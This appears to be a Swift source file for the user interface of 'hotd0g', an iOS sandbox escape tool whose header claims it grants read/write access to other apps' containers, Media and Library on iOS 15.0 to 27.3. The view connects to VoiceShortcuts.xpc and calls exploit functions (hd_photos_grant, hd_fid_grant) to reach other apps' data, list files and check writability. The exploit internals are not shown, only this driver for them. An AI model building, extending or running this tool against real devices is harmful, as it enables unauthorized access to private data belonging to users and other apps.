//
//  Hotd0gView.swift
//  Cardboard
//
//  hotd0g sandbox escape (iOS 15.0 - 27.3). Read/write access to
//  /private/var/mobile/Containers, Media and Library.
//

import SwiftUI

struct Hotd0gView: View {
    @EnvironmentObject var mgr: CardboardManager
    @State private var path = "/private/var/mobile/Media"
    @State private var connected = false
    @State private var showLog = true

    var body: some View {
        NavigationStack {
            Form {
                Section("Target Path") {
                    TextField("Target", text: $path)
                        .disableAutocorrection(true)
                        .textInputAutocapitalization(.never)
                }

                Section("Connect") {
                    Button("Connect to VoiceShortcuts.xpc") { connect() }
                }

                Section("Reach") {
                    Button("Reach app containers (other apps' data)") { reachContainers() }
                    Button("Reach via Photos (Media)") { reachPhotos() }
                        .disabled(path.isEmpty)
                    Button("Reach via fid= (Library inode)") { reachFid() }
                        .disabled(path.isEmpty)
                }

                Section("Identity") {
                    Button("Show app identity (unentitled)") { showIdentity() }
                }

                Section("Log") {
                    ScrollViewReader { proxy in
                        ScrollView {
                            Text(mgr.logOutput)
                                .font(.system(.footnote, design: .monospaced))
                                .textSelection(.enabled)
                                .fixedSize(horizontal: false, vertical: true)
                                .frame(maxWidth: .infinity, alignment: .leading)
                                .id("bottom")
                        }
                        .frame(height: 280)
                        .onChange(of: mgr.logOutput) { _ in
                            withAnimation { proxy.scrollTo("bottom", anchor: .bottom) }
                        }
                    }
                }
            }
            .navigationTitle("hotd0g")
            .navigationBarTitleDisplayMode(.inline)
            .onAppear {
                hd_set_logger { line in
                    let text = line ?? ""
                    DispatchQueue.main.async { mgr.logOutput += text + "\n" }
                }
            }
        }
    }

    private func dict(_ v: Any?) -> [AnyHashable: Any] { v as? [AnyHashable: Any] ?? [:] }

    func connect() {
        let r = dict(hd_connect())
        connected = r["ok"] as? Bool ?? false
        mgr.logOutput += "connect: ok=\(connected) control=\(r["control"] ?? "?")\n"
    }

    func reachPhotos() {
        if !connected { connect() }
        report(route: "photos", grant: dict(hd_photos_grant(path)), resolvedKey: "url")
    }

    func reachFid() {
        if !connected { connect() }
        report(route: "fid=", grant: dict(hd_fid_grant(path)), resolvedKey: "resolved")
    }

    func reachContainers() {
        if !connected { connect() }
        report(route: "containers", grant: dict(hd_photos_grant("/private/var/mobile/Containers/Data/Application")), resolvedKey: "url")
    }

    func showIdentity() {
        let r = dict(hd_identity())
        mgr.logOutput += "identity: bundle=\(r["bundleID"] ?? "?") os=\(r["os"] ?? "?") build=\(r["build"] ?? "?") uid=\(r["uid"] ?? "?")\n"
    }

    private func report(route: String, grant: [AnyHashable: Any], resolvedKey: String) {
        let ok = grant["ok"] as? Bool ?? false
        let resolved = grant[resolvedKey] as? String ?? ""
        let tokenClass = grant["tokenClass"] as? String ?? "none"
        mgr.logOutput += "[\(route)] ok=\(ok) resolved=\(resolved.isEmpty ? "?" : resolved) token=\(tokenClass)\n"
        guard ok, !resolved.isEmpty else {
            mgr.logOutput += "[\(route)] not reached: \(grant["error"] ?? grant["detail"] ?? "?")\n"
            return
        }
        let status = dict(hd_status(resolved))
        let writable = status["writable"] as? Bool ?? false
        mgr.logOutput += "[\(route)] W_OK=\(writable) (token class '\(tokenClass)')\n"
        let entries = dict(hd_list(resolved))["entries"] as? [[AnyHashable: Any]] ?? []
        mgr.logOutput += "[\(route)] listed \(entries.count) entries\n"
        for e in entries.prefix(8) {
            mgr.logOutput += "    \(e["isDir"] as? Bool == true ? "d" : "-") \(e["name"] ?? "")\n"
        }
    }
}
